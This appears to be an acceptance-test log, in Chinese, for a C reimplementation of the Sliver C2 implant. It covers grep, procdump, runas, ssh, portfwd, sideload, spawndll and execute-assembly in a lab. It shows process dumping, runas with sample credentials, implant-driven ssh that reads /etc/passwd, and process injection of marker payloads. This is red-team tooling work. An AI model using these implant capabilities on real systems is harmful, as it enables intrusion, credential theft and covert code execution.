- 若列表出现历史残留名，记录名字（来自 `index.txt`）。

### 42.7 判定

- 42.4 满足 → **`extensions`（列表）PASS**；42.5 只记录实际行为。
- 之后单独验收：`extensions load` / `extensions install` / `extensions rm` / `wasm call`。

### 42.8 验收结果（2026-12-16，Windows+Linux Release session+mtls，PASS）

- 命令实际为 **`extensions list`**（`extensions` 单独执行只打印帮助——验收单 42.3 的写法已在此更正）；
- 服务端控制台里 `extensions` 下**只有 `list`** 子命令（`load`/`install`/`rm` 只在客户端 `sliver-client` 的命令集里，见
  `client/command/extensions/commands.go` 的 `SliverCommands` 与 `Commands` 两个入口）；
- Windows（IMMEDIATE_WHARF）与 Linux（ILL_PROSE）：`extensions list` **返回空**、无报错、不崩溃；`whoami`、`ls` 正常；
- 空列表 = 当前 session 没有已加载扩展，符合预期（空 registry 不是错误）。

**判定：`extensions`（列表）PASS。**（`load`/`install`/`rm` 与 `wasm call` 不在本次范围。）

---


### 43.8 验收结果（2026-12-16，Windows+Linux session+mtls，**未通过**）

| 现象 | Windows | Linux | 判定 |
|---|---|---|---|
| 命中行**不显示行文本**：只有 `result.txt: Line 20:`，冒号后为空 | 有 | 有 | **缺陷 #75a** |
| `-A 1` / `-B 1` 与不带时输出完全相同 | 有 | 有 | **缺陷 #75b** |
| `grep "hello" <目录> -r` | `grep: cannot read path` | `Found 0 matching lines …`（**静默 0 命中**） | **缺陷 #75c**（Linux 静默成功） |
| `grep "hello" result.txt` 命中计数/行号 | 1/2 行正确（Line 20 / Line 13,18） | 1 行正确（Line 5） | 计数与行号正确 |

**根因（已核对代码）**

| # | 根因 | 位置 |
|---|---|---|
| 75a | `sliver_grep_encode` 只写 `LineNumber(1)` 与 `Line(3)`，**不写 `Positions(2)`**；客户端 `printGrepResults` 用 `grepLineResult(lineResult.Positions, line, …)` 渲染文本 → Positions 为空则文本为空 | `src/proto/proto.c: sliver_grep_encode`；客户端 `client/command/filesystem/grep.go` |
| 75b | 编码器同样**不写 `LinesBefore(4)` / `LinesAfter(5)`**（handler 已填 `hits.before/after`，但从未序列化） | 同上 |
| 75c | handler 只用 `fopen(path)` 读文件：Windows 打开目录失败 → 报 `cannot read path`；Linux `fopen(目录)` 成功但 `fgets` 读不到内容 → 0 命中且无错误。`-r` 的 `recursive` 字段解码后未使用 | `src/rpc/dispatch.c: handle_grep_v2 / grep_file_ctx` |

**结论：`grep` 未通过**（计数/行号正确，但文本与上下文丢失、`-r` 跨平台不一致）。修复方向：编码 Positions(2)（Start/End 由匹配偏移算出）+ LinesBefore(4)/LinesAfter(5)；`grep_file_ctx` 前 `stat` 判目录：递归未实现时**两端一致地明确报错**（或实现递归）。改动层 `src/proto` + `src/rpc` → 共享层，按 `110` 走全矩阵 + 双平台真机复测 `grep`。


### 43.9 复测结果（2026-12-16，Windows+Linux session+mtls，**用户验收通过**）

| 命令 | Windows（OUTSTANDING_EXTREME） | Linux（GENEROUS_ACRYLIC） |
|---|---|---|
| `grep "hello" result.txt` | `result.txt: Line 20: hello`（文本已出现） | `result.txt: Line 5: hello` |
| `grep -A` / `-B` | `-A 3`/`-B 3` 显示 `(match on line 20)` + 上下文；**`-A 1`/`-B 1` 未出现上下文块** | `-A 1`/`-B 1` 正常显示上下文 |
| 不存在的词 | `Found 0 matching lines` | 同 |
| `-r` 目录 | **`grep: cannot read path`**（与 Linux 文案不一致） | `grep: path is a directory (recursive search is not supported)` |
| 回归 | `whoami` / `ping` 正常 | 同 |

**结论：用户验收通过**（文件级 grep：文本与上下文已可见，-r 不再静默 0）。

**残留观察项（不阻塞，记录待查）**

1. Windows 上 `-A 1` / `-B 1` 没有上下文块（`-A 3` / `-B 3` 有）→ 上下文条数的边界可能 off-by-one（Linux 的 `-A 1` 正常）；
2. Windows 的 `-r` 仍报 `grep: cannot read path`，未走到新加的目录守卫（`sliver_fs_is_dir` 在 Windows 上可能未返回 1）；
3. 递归搜索仍未实现；`-i` / `-e` 仍未解码。

## 43. `grep`（B 区第 7 条）

### 43.1 会话/前置

- Windows 或 Linux Release 植入体（session 或 beacon）；
- 目标上准备一个**文本文件**（内容可分辨，如含 `hello` 与 `world` 各若干行）。

### 43.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体（`dispatch.c: handle_grep_v2`） |
|---|---|---|
| 请求字段 | `GrepReq{Pattern, Path, Recursive, Before, After, Flags, Request}` | `sliver_grep_req_decode` 解 `Pattern/Path/Recursive/Before/After`；**`-i` insensitive、`-e` exact 对应的 Flags 未解码** |
| 文件 | 按行匹配，支持 `-A/-B/-C` | `grep_file_ctx(path, pattern, before, after, …)`：**支持文件 + 上下文行** |
| 目录（`-r`） | 递归遍历文件 | **`recursive` 只解码不使用**：传入目录会走 `grep_file_ctx(目录)` → 预计 `grep: cannot read path`（**已知缺口**，`103` 记"递归待对"） |
| 结果 | `Grep{FileName, Matches[]}` | `sliver_grep_encode` 同消息；命中上限 64 条 |

### 43.3 带参数的命令

```text
grep "hello" <远端文本文件> -A 1
grep "hello" <远端文本文件> -B 1
grep "hello" <远端含该文本的目录> -r
grep "(不存在的词)" <远端文本文件>
```

### 43.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `grep "hello" <文件>` | 输出命中行（带行号/文件名），无错误 | |
| `grep "hello" <文件> -A 1` | 命中行 + 后一行 | |
| `grep "hello" <文件> -B 1` | 命中行 + 前一行 | |
| `grep "(不存在的词)" <文件>` | 无命中、无错误 | |

### 43.5 已知缺口（记录实际行为，不算本轮失败）

| 命令 | 预期行为 | 实测 |
|---|---|---|
| `grep "hello" <目录> -r` | **当前实现不支持递归**：预计 `grep: cannot read path`（不崩溃、会话不掉） | |
| `grep -i` / `grep -e` | 我方未解码 Flags → 按普通大小写/子串匹配，记录实际行为即可 | |

### 43.6 排障

- 记录每条输出的命中行数、是否有行号、是否带前后文；
- 若普通文件 grep 也报 `cannot read path`：查路径与读权限；
- 若 `-r` 返回空列表且无错误（"静默成功"）→ 记缺陷（应显式报错或实现递归）。

### 43.7 判定

- 43.4 全部满足 + 43.5 的 `-r` 行为符合"明确报错或实现递归" → **`grep` PASS（文件级）**；
- 递归 / `-i` / `-e` 记为功能缺口，是否补由你决定（若补，按 `src/rpc` 共享层走全矩阵）。

---


### 44.8 验收结果（2026-12-16，Windows session+mtls，PASS）

- `procdump -p 1632 -s test.dmp` → `[*] Process dump stored in: test.dmp`；
  **该文件在控制台所在机器的工作目录**（`D:\GOPATH\src\C2\sliver\test.dmp`，32988 字节，文件头 `MDMP`），
  不在目标机桌面——这是 Sliver 的既有语义：`procdump -s` 是**控制台本地路径**（`client/command/processes/procdump.go: PrintProcessDump`
  用 `os.OpenFile(saveTo, …)` 本地写文件；不带 `-s` 时写 `os.CreateTemp`），不是目标机路径；
- `-s C:/Users/Dokey/Desktop/test.dmp` 报 `Error creating file: open …: The system cannot find the path specified`：
  同因（操作机上没有 `C:/Users/Dokey/Desktop`）；
- `-s C:\Users\Dokey\Desktop\test.dmp` 打成了 `C:UsersDokeyDesktoptest.dmp`：控制台输入把反斜杠吃掉（输入层问题，不是命令缺陷）；
- Linux `procdump`（无参数）→ `[!] Invalid process target`：符合预期（必须给 `-p` 或 `-n`）；
- Linux 未做有效转储测试（本轮无 Linux 转储样本）。

**判定：`procdump` PASS（Windows 转储有效：MDMP / 32988 B）。** 目标机原生转储（Linux）与错误用例另行记录。

**结论/用法提示**：`-s` 给**控制台机器**上可写的路径；相对路径落在控制台当前工作目录；要看转储就在控制台机器上看。

## 44. `procdump`（B 区第 8 条）

### 44.1 会话/前置

- Windows Release 植入体（session 或 beacon）；Linux 可顺测一条（若未实现应明确拒绝）。
- 先准备一个测试进程（如 `execute --background notepad`），记下 PID。

### 44.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 请求 | `ProcessDumpReq{Pid=1, Timeout=2, Request=9}` | 同（`handle_procdump`） |
| Windows 实现 | `MiniDumpWriteDump` 写转储文件（`Dump` 返回文件数据/路径） | 平台层同（`sliver_proc_dump`，`P2 PROCDUMP ok` 的 harness 断言覆盖） |
| POSIX | 参考实现走 `gcore`/ptrace 路径（或拒绝） | 以实测为准：未实现时应返回明确错误，不是空成功 |
| 失败 | 权限不足/进程不存在 → `Response.Err` | 同 |

### 44.3 带参数的命令

```text
procdump -p <PID> -s C:/Users/Dokey/Desktop/test.dmp
procdump -n notepad -s C:/Users/Dokey/Desktop/test2.dmp
```

### 44.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `procdump -p <PID> -s <文件>` | 成功；`<文件>` 存在且大小 > 0（真机 Windows 转储，如 `MDMP` 头） | |
| `procdump -n <进程名> -s <文件>` | 同上（按名查 PID） | |
| 回归 | `whoami` / `ping`（session）或 `ls`（beacon）正常 | |

### 44.5 错误用例

| 命令 | 期望 | 实测 |
|---|---|---|
| `procdump -p 999999 -s <文件>` | 明确失败（进程不存在/拒绝），不崩溃 | |
| 不存在的进程名 `-n no_such_proc_xyz` | 明确失败 | |

### 44.6 排障

- 记录输出、目标 PID、生成文件路径与大小（`ls` 看大小；Linux 用 `stat`）；
- 若失败：记录错误文案（是否含 win32 码/命令名）；
- 若生成 0 字节文件：视为缺陷（应报错或给有效转储）。

### 44.7 判定

- 44.4 满足 + 44.5 明确失败 → **`procdump` PASS**；POSIX 若明确拒绝，记录为"未实现（与官方差异）"。

---


### 45.8 验收结果（2026-12-16，Windows session+mtls，PASS）

| # | 实测 |
|---|---|
| 1 | `runas -u slivertest -P P@ssw0rd! -p notepad -a ""` → `[*] Successfully ran notepad on COMPETITIVE_PLOWMAN`（**立即返回、会话未掉**） |
| 2 | `ps -f` 显示 `6488 5344 DESKTOP-MD1B0D6\slivertest x64 notepad.exe`（owner 为新用户） |
| 3 | 错误密码 `-P P@ssw0rd!123` → `FailedPrecondition desc = runas: could not start 'notepad' as 'slivertest'`（明确失败，会话未掉） |
| 4 | 不存在用户 `-u nosuchuser_xyz` → 同上文案（明确失败） |
| 5 | `runas -p notepad`（无用户名）→ 客户端侧 `Please specify a username` |
| 6 | `terminate 6488` 可正常清理；会话持续可用 |

**结论：`runas` PASS。** 记录：失败文案 `runas: could not start '<prog>' as '<user>'` **不带 win32 码**（与官方 `ps.Kill` 错误文本的差异，同 `terminate`）。

## 45. `runas`（B 区第 9 条，Windows 专属）

### 45.1 会话/前置

- Windows Release 植入体（session 或 beacon）；
- 需要一组**有效凭据**（本地账号或域账号）才能验成功路径；没有有效凭据时只验**拒绝路径**。

### 45.2 技术对比

| 项 | 官方 Go 植入体 | 我方 C 植入体 |
|---|---|---|
| 请求 | `RunAsReq{Username=1, ProcessName=2, Args=3, Domain=4, Password=5, ShowWindow=6, NetOnly=7, Request=9}` | 同（`handle_runas`） |
| 行为 | `CreateProcessWithLogonW`（`NetOnly` 用 `LOGON_NETCREDENTIALS_ONLY`）启动新进程 | 平台层同（`src/platform/win32/runas.c`）；harness 有 `P2 RUNAS ok`（错误凭据拒绝断言） |
| POSIX | 无此命令语义 | `gui` 平台限制可拒绝 |

### 45.3 带参数的命令（flag 以 `--help` 为准：`-P`=password，`-p`=process，`-a`=args，`-d`=domain）

```text
runas -u <user> -P <password> -d <domain> -p notepad -a ""
runas -u <user> -P 错误的密码 -d <domain> -p notepad
```

### 45.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| 有效凭据 `runas … -p notepad` | 成功，目标机上出现新进程（`ps` 可见，owner 为新用户） | |
| 无效凭据/密码 | 明确失败（win32 1326 等），不崩溃、会话不掉 | |
| 回归 | `whoami` / `ping`（session）正常 | |

（若手上没有有效凭据：只做错误凭据拒绝，成功路径记 NOTE。）

### 45.5 错误用例

| 命令 | 期望 |
|---|---|
| 空用户名 `runas -p notepad` | 明确报错（参数缺失） |
| `runas -u nosuchuser -P x -p notepad` | 明确失败（win32 1326/1327），不崩溃 |

### 45.6 排障

- 记录输出与 win32 码；记录 `ps` 里是否出现新进程（成功时）；
- 若返回成功但进程不存在：缺陷（假成功）。

### 45.7 判定

- 错误凭据明确失败（含 win32 码） + 有有效凭据时成功且进程可见 → **`runas` PASS**；无有效凭据 → 记 NOTE。

---


### 46.8 更正与说明（2026-12-16，来自首轮实测）

**`-i` 是控制台机器（controller，即运行 sliver-server/控制台的那台）上的路径，不是目标机路径。**
`client/command/exec/ssh.go` 用 `os.ReadFile(privateKeyPath)` 在控制台侧读文件，把字节作为 `SSHCommandReq.PrivKey(6)` 发给植入体；
植入体把 key 写到目标机临时文件后调用 `ssh`，用完删除。因此此前 `-i C:/Users/Dokey/.ssh/id_ed25519` / `-i /home/kali/.ssh/...`
报 `open ...: The system cannot find the path specified` 是**控制台机器上没有这个路径**，不是植入体缺陷。

植入体构造的命令行（`dispatch.c: handle_ssh_command`）：

```
ssh -o StrictHostKeyChecking=no -o BatchMode=yes -p <port> [-i <tmpkey>] <user>@<host> <command>
```
- `BatchMode=yes` → 不会交互等待；`StrictHostKeyChecking=no` → 不需要 known_hosts；
- 带 `-P` 但没带 `-i` → 直接拒绝：`ssh: password authentication needs sshpass, which this implant does not bundle; use PrivKey instead`；
- 未给 key 也未给 password → 交给 ssh 以 BatchMode 认证，会快速失败；
- 成功时返回远程命令的 stdout（退出码非 0 时见错误字段）。

**最简验收（Windows 目标 → Kali sshd）**：把私钥放在**控制台机器**可读路径（例如 `D:/GOPATH/src/C2/sliver/id_ed25519`，
即此前 download 的落点），然后：

```text
ssh -l kali -p 22 -i D:/GOPATH/src/C2/sliver/id_ed25519 192.168.109.142 "id"
```
期望直接输出 `uid=1000(kali) gid=1000(kali) ...`；不再报 open 错误。


### 46.9 复测结果（2026-12-16，**未通过**，勿按 PASS 记）

- `ssh -l kali -p 22 -i D:/GOPATH/src/C2/sliver/id_ed25519 192.168.109.142 "id"` →
  `[*] Output:` `uid=1000(kali) gid=1000(kali) groups=…`，**会话保持在线**（不再 Lost session）；
- 同一次返回的 `StdErr` 有一行 `fcntl(-2, F_GETFL): Bad file descriptor` —— Windows OpenSSH 客户端在 stdin 为 NUL 设备时打的噪音，不影响命令输出；
  记为观察项（不影响判定）；
- 日志证明路径正确：`rpc: ssh kali@192.168.109.142 exit 0 (229/41 bytes)`；
- 根因链闭环：同步 60 s proc_exec 阻塞读循环（`#79`）→ worker 线程；随后输出为空 → 捕获缓冲非 NUL 终止而 `put_string` 用 `strlen`（本提交按长度编码）。

**结论：`ssh` PASS（成功路径、会话稳定）。** 已知差异/观察：依赖目标机 `ssh` 客户端；密码认证无 key 时明确拒绝（需 sshpass）；`StdErr` 的 fcntl 噪音。

**更正（用户指正）**：上面的成功记录来自 `--debug --debug-file` 生成的 **Release (runtime log ON)** 植入体；
同样的源码用 **Release（runtime log OFF）** 生成时，`ssh` **输出为空**（会话不掉）。因此 `ssh` 尚未通过，
`97 #81` 记录该差异；`114` 不把 `ssh` 记为 PASS。


## 46. `ssh`（B 区第 10 条）

### 46.1 会话/前置

- Windows 或 Linux Release 植入体（session 或 beacon）；
- 目标机上存在 `ssh` 可执行文件（我方实现是**调用系统 ssh 客户端**，`src/platform/*/ssh.c` 的 `sliver_ssh_exec` → `sliver_proc_exec("ssh", …)`；官方 Go 是内置 SSH 客户端、不依赖系统 ssh）；
- 测试用的 SSH 主机/账号任意（最好是同一 VM 上另起的 sshd 或另一台机器）。

### 46.2 技术对比

| 项 | 官方 Go 植入体（内置 SSH 客户端） | 我方 C 植入体 |
|---|---|---|
| 参数 | `-l login`、`-p port`、`-i private-key`、`-P password`、`host command...`（`args[0]` 是 host，其余 join 为命令） | 同请求字段（`SSHCommandReq`） |
| 实现 | Go `golang.org/x/crypto/ssh`，非交互 | **外部 `ssh` 命令**（`sliver_proc_exec("ssh", …)`）：依赖目标机有 ssh 客户端；密码认证在无 tty 下可能无法交互；私钥文件需在目标机上 |
| 输出 | stdout/stderr/pid/status | 同（`sliver_proc_exec` 捕获） |
| 差异 | — | 依赖系统 ssh；密码交互很可能失败（需用 key 或目标机免密） |

### 46.3 带参数的命令

```text
ssh -l <user> -p 22 -i <目标机上的私钥路径> <host> "<命令>"
ssh -l <user> -p 22 -P <password> <host> "id"
```

### 46.4 期望 vs 实测

| 命令 | 期望 | 实测（请贴输出） |
|---|---|---|
| `ssh -l <user> -p 22 -i <key> <host> "id"` | 输出远程命令结果（如 `uid=…`），无报错 | |
| `ssh -l <user> -p 22 <host> "id"`（无凭据） | 明确失败（认证失败/无法交互），不挂起 | |
| 不存在的 host `ssh -l x -p 22 203.0.113.1 "id"` | 明确连接失败（超时/拒绝），会话不卡死 | |
| 回归 | `whoami`/`ping`（session）正常 | |

### 46.5 错误用例

| 命令 | 期望 |
|---|---|
| 缺参数（`ssh` 无 host） | 客户端侧参数错误 |
| 不存在的私钥路径 | 明确失败 |

### 46.6 排障

- 记录完整输出（stdout + stderr）与是否超时；
- 若目标机没有 `ssh` 命令 → 记"依赖系统 ssh，目标机无此命令则失败"，作为与官方（内置客户端）的差异记录；
- 若密码认证卡住（无 tty 交互）→ 记录为已知限制（用 key 认证验成功路径）。

### 46.7 判定

- 46.4 前三条（成功路径可用 key 验；失败路径明确失败不挂起）满足 → **`ssh` PASS**；
- "依赖系统 ssh 客户端、密码非交互受限"作为与官方的差异记录（是否改内置客户端另议，属大改动）。

---

## 47. `portfwd`（B 区第 11 条，**仅 session**；当前只实现 dial）

### 47.1 前置

- **session**（非 beacon）；Windows 或 Linux 均可。客户端 `portfwd` 加了 `flags.RestrictTargets(SessionCmdsFilter)`，beacon 不可用属预期。
- 目标机可到达一个 TCP 服务（例如 Kali 的 sshd `192.168.109.142:22`）。

### 47.2 命令（三条，看 help：`-r/--remote <host:port>`，`-b/--bind 127.0.0.1:8080`，`-i/--id`）

```text
portfwd add -r 192.168.109.142:22 -b 127.0.0.1:2222
portfwd rm -i <上一步返回的 id>
```
（另可在控制台看 `portfwd` 列表，如有。）

### 47.3 期望 vs 实测

| 项 | 期望 | 实测（请贴输出） |
|---|---|---|
| `portfwd add …` | 返回 portfwd id、绑定 `127.0.0.1:2222` 成功 | |
| 控制台上验证转发端口 | `Test-NetConnection 127.0.0.1 -Port 2222`（PowerShell）或 `nc -zv 127.0.0.1 2222` 成功；最好能 `ssh -p 2222 -l kali 127.0.0.1 id` 拿到 `uid=1000(kali)` | |
| `portfwd rm -i <id>` | 移除成功；转发端口不再接受连接 | |
| 错误用例：`portfwd add -r 127.0.0.1:59999 -b 127.0.0.1:2223` | 连接失败明确报错（或工具标记失败）；不崩溃、会话不掉 | |
| 回归 `whoami`/`ping` | 正常 | |

### 47.4 说明

- 我方当前只实现 **dial** 方向（目标 → 远端），没有完整 `portfwd` 语义（`rportfwd` 未实现）；
- 控制台绑定发生在**控制台机器**（`-b` 的本地地址），`-r` 是**目标机视角**的主机端口。

### 47.5 判定

- `portfwd add` 成功且通过绑定端口能访问到远端服务；`rm` 后关闭；错误端口明确失败 → **`portfwd`（dial）PASS**；
- 若 add 成功但访问不通 → 记录为缺陷并贴输出。

### 46.10 Linux 复测（2026-12-16，ec16dcf6，PASS）

`ssh -l kali -p 22 -i D:/GOPATH/src/C2/sliver/id_ed25519 192.168.109.142 "id"` → `uid=1000(kali) gid=1000(kali) …`；
`cat /etc/passwd` 全文返回（连续 3 次）；无 `UNPROTECTED PRIVATE KEY FILE`；会话不掉。
**结论：`ssh` 双平台 PASS**（Windows：worker 线程 + 按长度编码 + NUL 可继承 + SW_HIDE + ssh 专属 stdin 管道；
Linux：临时 key chmod 0600）。

### 47.9 验收结果（2026-12-16，Windows + Linux session+mtls，**PASS**）

| 平台 | add | 控制台端口 | 经端口 ssh | rm | 说明 |
|---|---|---|---|---|---|
| Windows（00e09121） | `-r 192.168.109.142:22 -b 127.0.0.1:2222` → id **1** | `Test-NetConnection` True | 经 2222 拿到 `uid=1000(kali)` | `rm -i 1` ✓，之后端口 refused | `rm -i 0` → `Must specify a valid portfwd id`：**id 从 1 开始**，正常 |
| Linux（878ec6c6） | `-r 192.168.109.142:22 -b 127.0.0.1:2224` → id **3** | True | 经 2224 拿到 `uid=1000(kali)` | `rm -i 3` ✓ | 同上 |

**错误用例预期更正**（原先写成"add 失败"是验收单的错）：

`portfwd add -r 127.0.0.1:59999` 也显示创建成功并出现在 `portfwd` 列表 —— 这**与官方参考实现一致**：
`client/command/portfwd/portfwd-add.go` 只做 `validatePortfwdRemoteAddress` + `tcpProxy.Start()`（在**控制台机器**绑本地监听）+ 打印
`Port forwarding …`；真正向目标机 dial 是在**每次有连接进来时**才发生（`client/core/portfwd.go` 的
`ChannelProxy.HandleConn → dialImplant → Rpc.CreateTunnel → Rpc.Portfwd`）。因此对端不可达不会让 `add` 报错。

**真正的错误呈现方式（可选复测）**：保留错误的转发，在控制台机器连它：
`Test-NetConnection 127.0.0.1 -Port 2223`（本地监听会 accept），随后 tunnel 建立时向目标机 dial `127.0.0.1:59999` 失败，
连接被关闭；服务端日志出现 `[tcpproxy] Failed to dial implant …`（客户端 `log.Printf`）。这是参考行为，不是缺陷。

**`-k/--keepalive`**：help 里有；参考实现里它只在**每次连接**的 `Portfwd` RPC 请求中作为 `KeepAlive`(秒) 发送
（`portfwd.go:364`），`portfwd add` 本身不发；我方 `portfwd add` 行为与之一致（帮参数、延迟 dial 相同）。

**结论：`portfwd`（dial 方向）双平台 PASS。** 已知差异（既存）：仅 dial（`rportfwd` 未实现）。

---

## 48. `sideload`（完整功能验收，Windows + Linux）

### 48.1 前置与准备

**Windows**：服务端会先用 Donut 把输入 PE 转成 shellcode 再发给植入体（`server/rpc/rpc-tasks.go`），所以
`binPath` 是**控制台机器**上的 DLL/EXE 文件。测试用最小 DLL（DllMain 里写标记文件）或 EXE（写标记文件）。

```c
// sl_marker.c  ->  cl /LD sl_marker.c  (x64 Native Tools)
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
  if (r == DLL_PROCESS_ATTACH) {
    HANDLE f = CreateFileA("C:\\Users\\Dokey\\Desktop\\sl_ok.txt", GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD n = 0; if (f != INVALID_HANDLE_VALUE) { WriteFile(f, "ok", 3, &n, NULL); CloseHandle(f); }
  }
  return TRUE;
}
```
（也可以直接拿系统里任意一个带 DllMain 的 DLL，但产出不确定，建议用上面的标记 DLL。）

**Linux**：`Data` 是 .so 原样发给植入体；宿主进程以 `LD_PRELOAD=<memfd>`、`LD_PARAMS=<args>` 启动，**宿主必须自己退出**，
植入体等到宿主退出才回包（help 里已写明）。测试用最小 .so（构造函数里打印参数并 `_exit(0)`，需成功后就结束宿主）：

```c
// sl.c  ->  gcc -shared -fPIC -o sl.so sl.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) static void run(void) {
  const char *p = getenv("LD_PARAMS");
  printf("sideload ok %s\n", p ? p : "");
  fflush(stdout);
  _exit(0);
}
```

### 48.2 命令

Windows（宿主 `notepad.exe`，默认 `-k` 关闭时 Kill 语义由客户端 `Kill=!keepAlive` 决定）：
```text
sideload -p notepad.exe D:/GOPATH/src/C2/sliver/sl_marker.dll
sideload -p notepad.exe -A "hello" D:/GOPATH/src/C2/sliver/sl_marker.dll
```
Linux（宿主 `/bin/bash` 或任意进程；末尾参数是给库的 LD_PARAMS）：
```text
sideload -p /bin/bash D:/GOPATH/src/C2/sliver/sl.so hello world
```

### 48.3 期望 vs 实测

| 平台 | 期望 | 实测 |
|---|---|---|
| Windows | 命令正常返回（不报 `not implemented`），桌面出现 `sl_ok.txt`（内容 `ok`）；宿主进程结束后 `ps` 不再有 notepad（Kill=1 default）；会话不掉线 | |
| Linux | 返回 `sideload ok hello world`（Result），无报错；会话不掉线 | |
| 错误用例 | 宿主不存在：`sideload -p no-such-host.exe <payload>` → `sideload: cannot start the host process` | |
| 回归 | `whoami`/`ping`、`ps` 正常 | |

### 48.4 判定
- Windows 标记文件产生 + 返回成功 + 会话稳定；Linux 返回 `sideload ok hello world`；错误用例明确报错 → **sideload 双平台 PASS**。
- 若有差异，把完整输出、`ps`/文件检查结果发我。

### 48.5 首轮验收（2026-12-16）

- **Linux：PASS**。`sideload -p /bin/bash D:/GOPATH/src/C2/sliver/sl.so hello world` → 输出 `sideload ok hello world`（LD_PRELOAD memfd + LD_PARAMS 生效，宿主被 `_exit(0)` 结束，Result 正常回传）。
- **Windows：未通过**。`sideload -p notepad.exe D:/.../sl_marker.dll` 返回空 Output，桌面无 `sl_ok.txt`。已加 `sideload:` LOG_DEBUG 诊断（`97 #88`），待 `--debug` 构建日志定位。


**2026-12-16 官方对照**：官方 Go 植入体（WIDE_WRIST/04459565）跑同一条 `sideload -p notepad.exe …sl_marker.dll`
同样空 Output、无 sl_ok.txt。→ Windows sideload 的失败与 C 植入体实现无关（环境/Donut/fast-fail 0xC0000409），
我方与官方行为一致；Linux 侧已 PASS。待用户决定是否在关闭 VM Exploit Protection 后复测以取得真正成功证据。


### 48.6 Windows 复测结论（2026-12-16，PASS with notes）

`--debug` 日志（C 植入体，`97 #88` 诊断）：

| payload | 线程退出码 | 结果 |
|---|---|---|
| `sl_marker.dll`（122996 B Donut shellcode） | `0xC0000409`（fast-fail） | 无 `sl_ok.txt`；**官方 Go 植入体同命令同样空输出、无文件** |
| `sl_marker.exe`（30836 B Donut shellcode） | `0x00000000` | **桌面生成 `sl_ok.txt`，内容 `ok`**；宿主被终止；会话不掉 |

- **控制台空 Output 属预期**：`Result` 是宿主进程（notepad）的 stdout/stderr，Donut shellcode 是 exe 的 main 在 notepad 线程里跑，
  它的标准输出没有接到宿主管道上 → captured 0 字节；官方 Go 植入体同样如此（对照实验已证实）。
- **DLL 走 Donut 手动映射时 CRT 初始化 fast-fail（0xC0000409）**：官方 Go 植入体一模一样 → 环境/Donut/CRT 的既存限制，
  非 C 植入体差异（关 Exploit Protection 后仍同）。验收用 EXE payload 证明链路（宿主启动→写 payload→远端线程→等线程→杀宿主）；
- 错误用例 `sideload -p no-such-host.exe …` 由 harness 断言（`cannot start the host process`）。

**结论：`sideload` 双平台验收通过**（Linux .so + LD_PRELOAD/LD_PARAMS；Windows EXE payload + 标记文件；DLL 限制=官方一致）。

---

## 49. `spawndll`（Windows-only，完整功能验收）

### 49.1 前置

服务端要求 DLL 含导出函数名匹配 `-e`（默认 `ReflectiveLoader`）；它用 `getExportOffsetFromMemory` 求**文件偏移**，植入体把原始 DLL 字节写进宿主后在 `Data+Offset` 建远程线程（线程参数=Args 拼接串）。测试用一个**无导入、位置无关**的桩函数（返回特征退出码，便于在 `--debug` 日志确认真的执行了）：

```c
// sl_refl.c  (x64 Native Tools)
__declspec(dllexport) unsigned int __stdcall ReflectiveLoader(void *p) {
    (void)p;
    return 0x1234;
}
```
```powershell
cl /nologo /LD /GS- /NODEFAULTLIB /ENTRY:ReflectiveLoader sl_refl.c /Fe:sl_refl.dll
```
（需要真正的反射加载器时用 sRDI 的 ReflectiveLoader，这里只验协议链路。）

### 49.2 命令（`-p` 宿主，默认 `c:\windows\system32\notepad.exe`；`-e` 导出名，默认 `ReflectiveLoader`）

```text
spawndll -p notepad.exe D:/GOPATH/src/C2/sliver/sl_refl.dll
```

### 49.3 期望 vs 实测

| 项 | 期望 | 实测 |
|---|---|---|
| 命令返回 | 无 rpc error（`Result` 为空属预期：宿主 stdout/stderr 无输出） | |
| `--debug` 日志 | `sideload: host pid … remote … offset <非0> len …` 与 `remote thread exit code 0x00001234` → 证明在导出偏移处执行 | |
| 宿主 | Kill=1（默认）时被终止；会话不掉线（`ping`/`whoami`） | |
| 错误用例 | `spawndll -p no-such-host.exe D:/GOPATH/src/C2/sliver/sl_refl.dll` → `cannot start the host process` | |
| 错误用例 | 不带 ProcessName（直接发 RPC 才有）→ `ProcessName is required`（harness 已断言） | |

### 49.4 判分
- 命令成功返回 + 日志 `remote thread exit code 0x00001234` + 会话稳定 → **`spawndll` PASS**。
- 若退出码仍 `0xC0000409`（与 sideload 的 DLL 同）→ 记录为同环境的 Donut/CRT 类限制或桩函数问题（桩无 CRT 导入，理论不应 fast-fail）。

### 49.3 验收结果（2026-12-16，Windows，`--debug`，**PASS**）

日志（源码含 `2ace6a2`，`--debug` 植入体）：
```
rpc: type 40 -> handler table row 27
sideload: host pid 5228 thread 4504 remote 0000023A0BE30000 offset 1024 len 84480 arg 0 kill 1
sideload: remote thread exit code 0x00001234 (wait rc 0)
sideload: host pid 5228 terminated, captured 0 bytes
rpc: spawndll ran in pid 5228 (status 0, 0 bytes)
```
- `offset 1024`（服务端 `getExportOffsetFromMemory` 得到的 ReflectiveLoader 文件偏移）非 0，线程入口 = `remote+1024`；
- **退出码 0x00001234** = 桩函数返回值 → 证明在导出偏移处真的执行了；
- 宿主进程被终止（Kill=1），会话保持在线。
**结论：`spawndll` PASS**（Windows-only；POSIX 返回 UNSUPPORTED 与官方一致；错误用例由 harness 覆盖）。

---

## 50. `execute-assembly`（默认 out-of-process 路径）

### 50.1 前置

服务端先 `DonutFromAssembly` 把 .NET 程序集转成 shellcode 再发给植入体（`rpc-tasks.go ExecuteAssembly`），植入体只需在宿主进程里跑这段 shellcode（与 `spawndll` 同一核心）。准备一个最小 .NET 测试程序集（Windows 自带 `csc.exe`，.NET Framework 4.x）：

```csharp
// asm_ok.cs
using System;
class A {
    static void Main(string[] args) {
        Console.WriteLine("exec-assembly ok " + string.Join(",", args));
        System.IO.File.WriteAllText(@"C:\Users\Dokey\Desktop\asm_ok.txt", "ok " + string.Join(",", args));
    }
}
```
```powershell
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /nologo /out:asm_ok.exe asm_ok.cs
```
